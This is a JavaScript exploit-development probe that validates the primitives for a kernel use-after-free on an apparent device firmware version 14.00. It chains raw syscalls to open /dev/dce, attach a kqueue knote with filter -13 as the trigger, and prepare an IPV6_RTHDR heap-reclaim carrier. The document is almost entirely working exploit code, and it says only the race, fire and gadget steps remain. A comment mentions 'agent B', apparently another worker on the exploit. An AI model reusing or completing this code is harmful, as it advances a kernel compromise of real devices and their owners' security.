// F7 trigger-primitive validation (NON-DESTRUCTIVE: attach-only, no close-race, no fire). De-risks
// the F7 build on 14.00 while the bootstrap-read hunt runs. Confirms, with true errno via the UDP
// carrier: (1) open(/dev/dce) creates the pid-keyed softc; (2) kqueue()/kevent() syscalls work;
// (3) kevent(EV_ADD, filter=-13) ATTACHES a dce-event knote (ret 0) => the UAF trigger path exists
// on 14.00; (4) setsockopt(IPV6_RTHDR, 152B, segleft=9) ACCEPTS => the 256-zone reclaim carrier is
// live (agent B flagged dce_f7probe.js had segleft=0 -> EINVAL; here segleft=9=len/2 is correct).
// SAFE: we attach a knote to a LIVE softc (normal op) and never free/race/reopen; process-exit close
// runs the normal knote-drop dtor. Does NOT fire the write. Lint: ./lint.sh.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }
function errname(n) {
  const m = { '0': 'OK', '1': 'EPERM', '2': 'ENOENT', '9': 'EBADF', '14': 'EFAULT', '22': 'EINVAL', '38': 'ENOSYS', '45': 'EOPNOTSUPP' };
  return m['' + n] || `errno=${n}`;
}

const SYS_OPEN = 0x5, SYS_SOCKET = 0x61, SYS_BIND = 0x68, SYS_SETSOCKOPT = 0x69;
const SYS_SENDTO = 0x85, SYS_RECVFROM = 0x1d, SYS_KQUEUE = 0x16a, SYS_KEVENT = 0x16b;
const LVL_IPV6 = 41, OPT_RTHDR = 51;
const DCE_FILTER = 0xfff3;   // (short)-13
const EV_ADD = 0x0001;
const PORT = 0x3039;
// AF_INET, AF_INET6, SOCK_DGRAM, O_RDWR from core.js.

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const path = malloc(16);
  const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  // struct kevent (32B): ident@0, filter@8(s16), flags@0xa(u16), fflags@0xc, data@0x10, udata@0x18
  const kev = malloc(0x20);
  for (let i = 0; i < 0x20; i += 8) write64(kev + i, 0n);
  write64(kev + 0x00, 0n);            // ident = 0 (attach keys on pid, not ident)
  write16(kev + 0x08, DCE_FILTER);    // filter = -13
  write16(kev + 0x0a, EV_ADD);        // flags = EV_ADD

  // RTHDR 152B reclaim carrier, segleft=9=len/2
  const rbuf = malloc(152);
  for (let i = 0; i < 152; i += 8) write64(rbuf + i, 0xb7b7b7b7b7b7b7b7n);
  write8(rbuf + 0, 0); write8(rbuf + 1, 0x12); write8(rbuf + 2, 0); write8(rbuf + 3, 9);
  write32(rbuf + 4, 0);

  const sa = malloc(16);
  for (let i = 0; i < 16; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, AF_INET);
  write8(sa + 2, (PORT >> 8) & 0xff); write8(sa + 3, PORT & 0xff);
  write8(sa + 4, 0x7f); write8(sa + 7, 0x01);
  const scratch = malloc(8); write32(scratch, 0x5a5a5a5a);

  st = { scratch_off: scratch - backing };

  const usock = poc_syscall(SYS_SOCKET, [AF_INET, SOCK_DGRAM, 0]);
  const ubind = poc_syscall(SYS_BIND, [0, sa, 16]);
  const dceopen = poc_syscall(SYS_OPEN, [path, O_RDWR, 0]);
  const kq = poc_syscall(SYS_KQUEUE, []);
  const kevc = poc_syscall(SYS_KEVENT, [0, kev, 1, 0, 0, 0]);
  const errcall = { address: native_context.targets.errno_fn, args: [] };
  const csend = poc_syscall(SYS_SENDTO, [0, 0, 4, 0, sa, 16]);
  const crecv = poc_syscall(SYS_RECVFROM, [0, scratch, 4, 0, 0, 0]);
  const isock = poc_syscall(SYS_SOCKET, [AF_INET6, SOCK_DGRAM, 0]);
  const rthc = poc_syscall(SYS_SETSOCKOPT, [0, LVL_IPV6, OPT_RTHDR, rbuf, 152]);

  usock.forward = [{ to: ubind, arg: 0 }, { to: csend, arg: 0 }, { to: crecv, arg: 0 }];
  kq.forward = [{ to: kevc, arg: 0 }];
  isock.forward = [{ to: rthc, arg: 0 }];
  errcall.forward = [{ to: csend, arg: 1 }];

  // slots: 0 getpid,1 usock,2 ubind,3 dceopen,4 kq,5 kevc,6 errno,7 csend,8 crecv,9 isock,10 rthc
  st.usock = 1; st.ubind = 2; st.dceopen = 3; st.kq = 4; st.kevc = 5; st.crecv = 8; st.rthc = 10;
  return [usock, ubind, dceopen, kq, kevc, errcall, csend, crecv, isock, rthc];
}

function res32(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function poc_main() {
  if (!st) { beacon('F7V', 'state missing'); flush_beacons(); return; }
  const us = res32(st.usock), ub = res32(st.ubind), dce = res32(st.dceopen);
  const kq = res32(st.kq), kev = res32(st.kevc), rth = res32(st.rthc);
  const carrier_ok = us >= 0 && ub === 0 && res32(st.crecv) === 4;
  const errno_val = stage_view.getUint32(st.scratch_off, true) >>> 0;
  beacon('F7V', `dce_open=${dce} kqueue=${kq} kevent=${kev} kevent_errno=${carrier_ok ? errno_val + '(' + errname(errno_val) + ')' : 'CARRIER-FAIL'} rthdr152=${rth}`);
  flush_beacons();

  const kevOK = kev === 0;
  const rthOK = rth === 0;
  let v;
  if (dce < 0) v = `/dev/dce open failed (${dce}) — can't create the softc; F7 trigger unreachable this way.`;
  else if (kq < 0) v = `kqueue failed (${kq}) — kqueue syscall 0x16a wrong/blocked.`;
  else if (!kevOK) v = `kevent(filter=-13 EV_ADD) REJECTED (ret ${kev}, errno ${carrier_ok ? errname(errno_val) : '?'}) — the dce-event filter may differ on 14.00 or needs a different ident. F7 trigger NEEDS this; re-derive the filter number.`;
  else if (!rthOK) v = `kevent attach OK but RTHDR152 rejected (ret ${rth}) — reclaim carrier ABI off (check segleft/len). F7 reclaim needs this.`;
  else v = `F7 TRIGGER PRIMITIVES VALIDATED on 14.00: /dev/dce softc created, kqueue/kevent work, dce-event knote (filter -13) ATTACHES, and the 152B segleft=9 RTHDR reclaim carrier ACCEPTS. The UAF arm+reclaim path is live; only the close-race + fire + gadget-address remain. (Non-destructive: no free/race/fire performed.)`;
  beacon('F7V', `VERDICT ${v}`);
  flush_beacons();
}
